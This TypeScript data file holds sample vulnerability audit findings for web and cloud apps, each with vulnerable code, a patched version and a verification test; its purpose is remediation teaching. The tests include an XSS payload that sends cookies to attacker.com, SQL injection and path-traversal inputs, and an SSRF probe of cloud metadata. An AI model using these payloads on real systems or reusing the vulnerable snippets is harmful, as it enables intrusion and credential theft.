export interface VulnerabilityRecord {
  id: string;
  title: string;
  severity: 'Critical' | 'High' | 'Medium' | 'Low';
  description: string;
  impact: string;
  techStack: string;
  mitigationTitle?: string;
  optimizedMitigation?: string;
  vulnerableExample?: string;
  patchedCode?: string;
  verificationTest?: string;
  defenseInDepth?: string;
  remediationEffort?: string;
  cweId?: string;
  status: 'Pending' | 'Generating' | 'Mitigated' | 'Error';
}

export const SAMPLE_VULNERABILITY_DATASETS: {
  id: string;
  name: string;
  description: string;
  iconName: string;
  records: VulnerabilityRecord[];
}[] = [
  {
    id: 'owasp-top-10',
    name: 'OWASP Top 10 Web Audit Report',
    description: 'Comprehensive web application penetration test findings covering authentication, data storage, and input sanitization.',
    iconName: 'ShieldAlert',
    records: [
      {
        id: 'SEC-2026-001',
        title: 'SQL Injection in User Authentication Endpoint',
        severity: 'Critical',
        description: 'The authentication endpoint (/api/v1/auth/login) constructs dynamic raw SQL queries by concatenating raw username and password strings from the HTTP request body without parameterized statements or escaping.',
        impact: 'Unauthenticated attackers can bypass credentials, extract entire password hashes and customer PII, alter account balances, or execute administrative database commands.',
        techStack: 'Node.js / PostgreSQL',
        mitigationTitle: 'Implement Parameterized Prepared Statements & Query Parameter Binding',
        optimizedMitigation: 'Replace string concatenation with parameterized prepared statements ($1, $2). The database driver executes the query template and treats user parameters strictly as literal values, rendering SQL injection impossible.',
        vulnerableExample: `// VULNERABLE: Direct SQL string interpolation
const query = "SELECT id, email, password_hash, role FROM users WHERE email = '" + req.body.email + "'";
const result = await db.query(query);`,
        patchedCode: `// MITIGATED: Parameterized query binding
const query = 'SELECT id, email, password_hash, role FROM users WHERE email = $1';
const result = await db.query(query, [req.body.email]);

if (!result.rows.length || !await bcrypt.compare(req.body.password, result.rows[0].password_hash)) {
  return res.status(401).json({ error: 'Invalid email or password' });
}`,
        verificationTest: `curl -X POST /api/v1/auth/login -H "Content-Type: application/json" -d '{"email": "' OR '1'='1", "password": "foo"}' # Expect: 401 Unauthorized, not 200`,
        defenseInDepth: 'Assign the database user least privilege (no DROP, ALTER, or access to sensitive tables), and enforce Prisma/Drizzle ORM query builders.',
        remediationEffort: 'Low (< 1 hr)',
        cweId: 'CWE-89',
        status: 'Mitigated',
      },
      {
        id: 'SEC-2026-002',
        title: 'Stored Cross-Site Scripting (XSS) in Discussion Thread',
        severity: 'High',
        description: 'User markdown and HTML comments submitted via /api/comments are stored directly in the database and rendered in victim browsers using unescaped innerHTML attributes.',
        impact: 'Attackers can execute malicious JavaScript in victims\' sessions, steal session cookies or JWT tokens, perform unauthorized actions on behalf of logged-in users, and deface pages.',
        techStack: 'React / TypeScript',
        mitigationTitle: 'Strict DOMPurify HTML Sanitization and CSP Enforcement',
        optimizedMitigation: 'Sanitize all user-provided HTML with DOMPurify with an explicit allowlist of safe tags and attributes before rendering. Configure strict Content-Security-Policy (CSP) headers.',
        vulnerableExample: `// VULNERABLE: Direct dangerouslySetInnerHTML injection
function CommentView({ commentText }: { commentText: string }) {
  return <div dangerouslySetInnerHTML={{ __html: commentText }} />;
}`,
        patchedCode: `// MITIGATED: DOMPurify sanitization with strict tag allowlist
import DOMPurify from 'dompurify';

function CommentView({ commentText }: { commentText: string }) {
  const cleanHtml = DOMPurify.sanitize(commentText, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'code'],
    ALLOWED_ATTR: ['href', 'target', 'rel'],
  });
  return <div dangerouslySetInnerHTML={{ __html: cleanHtml }} />;
}`,
        verificationTest: `Payload: <img src=x onerror="fetch('https://attacker.com/steal?c='+document.cookie)"> # Expect tag to be sanitized and no outbound network request`,
        defenseInDepth: "Set HTTP response header: Content-Security-Policy: default-src 'self'; script-src 'self'",
        remediationEffort: 'Low (< 1 hr)',
        cweId: 'CWE-79',
        status: 'Mitigated',
      },
      {
        id: 'SEC-2026-003',
        title: 'Server-Side Request Forgery (SSRF) in Webhook Dispatcher',
        severity: 'Critical',
        description: 'The webhook notification service receives an arbitrary callback URL from users and sends HTTP POST requests directly from the backend server without verifying destination IP addresses.',
        impact: 'Attackers can probe internal VPC subnets, access cloud instance metadata (169.254.169.254) to steal temporary IAM credentials, and interact with internal redis or database ports.',
        techStack: 'Python / FastAPI',
        mitigationTitle: 'DNS Pre-Resolution, Private IP Blocklisting, and Egress Isolation',
        optimizedMitigation: 'Resolve destination hostname to an IP address before connecting, reject all loopback and private IP blocks (RFC 1918, 169.254.169.254, ::1), and restrict outbound traffic via dedicated proxy.',
        vulnerableExample: `# VULNERABLE: Unvalidated outbound requests
import httpx

@app.post("/api/webhook/test")
async def trigger_webhook(payload: WebhookRequest):
    async with httpx.AsyncClient() as client:
        return await client.post(payload.callback_url, json={"event": "ping"})`,
        patchedCode: `# MITIGATED: Validate protocol and block private IP address ranges
import ipaddress, socket
from urllib.parse import urlparse
import httpx

def is_safe_url(url: str) -> bool:
    parsed = urlparse(url)
    if parsed.scheme not in ('https', 'http'):
        return False
    # Resolve IP before sending
    ip = socket.gethostbyname(parsed.hostname)
    ip_obj = ipaddress.ip_address(ip)
    return not (ip_obj.is_private or ip_obj.is_loopback or ip_obj.is_link_local)

@app.post("/api/webhook/test")
async def trigger_webhook(payload: WebhookRequest):
    if not is_safe_url(payload.callback_url):
        raise HTTPException(status_code=400, detail="Invalid destination address")
    async with httpx.AsyncClient(timeout=5.0) as client:
        return await client.post(payload.callback_url, json={"event": "ping"})`,
        verificationTest: `curl -X POST /api/webhook/test -d '{"callback_url": "http://169.254.169.254/latest/meta-data/"}' # Expect: 400 Invalid destination address`,
        defenseInDepth: 'Deploy outbound network firewalls and disable IMDSv1 on cloud instances (enforce IMDSv2 with token hops = 1).',
        remediationEffort: 'Medium (2-3 hrs)',
        cweId: 'CWE-918',
        status: 'Mitigated',
      },
      {
        id: 'SEC-2026-004',
        title: 'Broken Object Level Authorization (BOLA/IDOR) in Order Invoices',
        severity: 'High',
        description: 'Endpoint GET /api/orders/{orderId}/invoice returns invoice details solely based on the orderId passed in the path parameter without validating whether the requesting user owns the order.',
        impact: 'Any authenticated user can enumerate consecutive order IDs and download confidential business invoices, tax numbers, and shipping addresses of all other customers.',
        techStack: 'Node.js / Express',
        mitigationTitle: 'Enforce Session Tenant Ownership Validation on Resource Lookups',
        optimizedMitigation: 'Include the authenticated user ID from the verified JWT/session in the database query where clause (e.g. WHERE id = :orderId AND user_id = :currentUserId).',
        vulnerableExample: `// VULNERABLE: Direct ID lookup without ownership verification
app.get('/api/orders/:orderId/invoice', requireAuth, async (req, res) => {
  const order = await db.orders.findUnique({ where: { id: req.params.orderId } });
  res.json(order);
});`,
        patchedCode: `// MITIGATED: Scope query to authenticated session user
app.get('/api/orders/:orderId/invoice', requireAuth, async (req, res) => {
  const order = await db.orders.findFirst({
    where: {
      id: req.params.orderId,
      userId: req.user.id, // Enforce tenant boundary
    },
  });
  if (!order) {
    return res.status(404).json({ error: 'Order not found' });
  }
  res.json(order);
});`,
        verificationTest: `As User A, send GET /api/orders/{User_B_OrderId}/invoice # Expect: 404/403 instead of 200 with another customer's data`,
        defenseInDepth: 'Implement Policy-Based Access Control (PBAC/CASL) and use non-sequential UUIDv4 for public-facing resource identifiers.',
        remediationEffort: 'Low (< 1 hr)',
        cweId: 'CWE-639',
        status: 'Mitigated',
      },
      {
        id: 'SEC-2026-005',
        title: 'Path Traversal and Arbitrary File Download in Report Generator',
        severity: 'High',
        description: 'The report download endpoint accepts a filename parameter such as GET /api/reports/download?file=quarterly.pdf and reads the file directly from disk without verifying canonical paths.',
        impact: 'Attackers can provide relative directory traversal sequences (../../../../etc/passwd or ../../.env) to read sensitive operating system files and environment secrets.',
        techStack: 'Go (Golang)',
        mitigationTitle: 'Canonical Path Resolution with Strict Directory Base Boundary Check',
        optimizedMitigation: 'Use filepath.Clean and verify with strings.HasPrefix that the resolved absolute path resides strictly inside the intended base directory.',
        vulnerableExample: `// VULNERABLE: Direct path joining without containment check
func DownloadReport(w http.ResponseWriter, r *http.Request) {
    fileName := r.URL.Query().Get("file")
    target := filepath.Join("/var/reports", fileName)
    http.ServeFile(w, r, target)
}`,
        patchedCode: `// MITIGATED: Canonicalize path and check base containment
func DownloadReport(w http.ResponseWriter, r *http.Request) {
    fileName := filepath.Base(r.URL.Query().Get("file")) // Strip directory components
    safeBase := "/var/reports"
    target := filepath.Join(safeBase, fileName)
    
    // Ensure clean absolute path stays within safeBase
    cleanTarget := filepath.Clean(target)
    if !strings.HasPrefix(cleanTarget, safeBase) {
        http.Error(w, "Access Denied", http.StatusForbidden)
        return
    }
    http.ServeFile(w, r, cleanTarget)
}`,
        verificationTest: `curl /api/reports/download?file=../../../../etc/passwd # Expect 403 Forbidden or 400 Bad Request`,
        defenseInDepth: 'Run the application process in a non-root read-only container with restricted filesystem mount permissions.',
        remediationEffort: 'Low (< 1 hr)',
        cweId: 'CWE-22',
        status: 'Pending',
      },
    ],
  },
  {
    id: 'cloud-microservices',
    name: 'Cloud-Native & Container Security Findings',
    description: 'Security vulnerabilities discovered in microservices, Docker configs, and distributed cloud services.',
    iconName: 'CloudAlert',
    records: [
      {
        id: 'CLOUD-2026-101',
        title: 'Hardcoded High-Entropy Cloud Secrets in Source Repository',
        severity: 'Critical',
        description: 'AWS access keys and third-party Stripe API secret tokens are checked directly into configuration files and source control.',
        impact: 'Anyone with read access to the repo or leaked build artifacts can drain cloud infrastructure, manipulate payment gateways, or impersonate company services.',
        techStack: 'Docker / Node.js / AWS',
        mitigationTitle: 'Migrate to Secret Managers & Ephemeral IAM Roles',
        optimizedMitigation: 'Revoke leaked keys immediately, store secrets in AWS Secrets Manager or HashiCorp Vault, and inject them as runtime environment variables. Use pre-commit hooks (TruffleHog / GitGuardian) to block commits.',
        vulnerableExample: `// VULNERABLE: Hardcoded credential constants
export const STRIPE_KEY = "sk_live_51MzaB...";
export const AWS_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE";`,
        patchedCode: `// MITIGATED: Secrets loaded at runtime from environment
import { z } from 'zod';

const EnvSchema = z.object({
  STRIPE_SECRET_KEY: z.string().min(1),
  DATABASE_URL: z.string().url(),
});

export const env = EnvSchema.parse(process.env);`,
        verificationTest: `Run git log -p | grep "sk_live" to verify removal; test that missing env var aborts startup with descriptive error.`,
        defenseInDepth: 'Enable AWS GuardDuty and IAM credential rotation policies (90 days).',
        remediationEffort: 'Medium (1-2 hrs)',
        cweId: 'CWE-798',
        status: 'Pending',
      },
      {
        id: 'CLOUD-2026-102',
        title: 'Insecure JWT Signature Verification (Algorithm Switching)',
        severity: 'Critical',
        description: 'Authentication middleware parses JSON Web Tokens without specifying the expected algorithm, allowing attackers to forge tokens using HMAC-SHA256 with the server public key or using the "none" algorithm.',
        impact: 'Attackers can forge arbitrary administrative JWT tokens and impersonate any user or super-admin account without knowing the secret.',
        techStack: 'TypeScript / Express',
        mitigationTitle: 'Strict Algorithm Enforcement in JWT Verification',
        optimizedMitigation: 'Explicitly specify algorithms: ["RS256"] in jwt.verify to reject unsigned "none" tokens and algorithm switching attacks.',
        vulnerableExample: `// VULNERABLE: Missing algorithms parameter
jwt.verify(token, publicKey, (err, decoded) => {
  req.user = decoded;
});`,
        patchedCode: `// MITIGATED: Whitelist allowed signature algorithms
jwt.verify(token, publicKey, { algorithms: ['RS256'] }, (err, decoded) => {
  if (err) return res.status(401).json({ error: 'Invalid or forged token' });
  req.user = decoded;
  next();
});`,
        verificationTest: `Craft token with header {"alg": "none"} and verify jwt.verify rejects with JsonWebTokenError: invalid algorithm`,
        defenseInDepth: 'Keep token lifetimes short (e.g. 15 minutes) with rotating refresh tokens stored in HTTP-only Secure SameSite cookies.',
        remediationEffort: 'Low (< 1 hr)',
        cweId: 'CWE-347',
        status: 'Pending',
      },
      {
        id: 'CLOUD-2026-103',
        title: 'Container Running as Root with Host Docker Socket Mount',
        severity: 'High',
        description: 'Dockerfile does not specify a non-root USER and docker-compose mounts /var/run/docker.sock into the container.',
        impact: 'If the containerized application is compromised, the attacker can break out to the host system and gain root control over the host node.',
        techStack: 'Docker / Linux',
        mitigationTitle: 'Drop Root Privileges and Remove Host Socket Mount',
        optimizedMitigation: 'Create a dedicated non-root user in the Dockerfile, switch to it with USER, and remove /var/run/docker.sock from container volumes.',
        vulnerableExample: `# VULNERABLE Dockerfile: Runs as root by default
FROM node:20-alpine
WORKDIR /app
COPY . .
RUN npm install
CMD ["node", "server.js"]`,
        patchedCode: `# MITIGATED Dockerfile: Dedicated non-root user
FROM node:20-alpine
WORKDIR /app
COPY package*.json ./
RUN npm ci --only=production
COPY . .
# Create and switch to unprivileged user
RUN chown -R node:node /app
USER node
EXPOSE 3000
CMD ["node", "server.js"]`,
        verificationTest: `docker run --rm <image> whoami # Output must be 'node', not 'root'`,
        defenseInDepth: 'Set securityContext: runAsNonRoot: true and readOnlyRootFilesystem: true in Kubernetes deployment spec.',
        remediationEffort: 'Low (< 1 hr)',
        cweId: 'CWE-250',
        status: 'Pending',
      },
    ],
  },
];
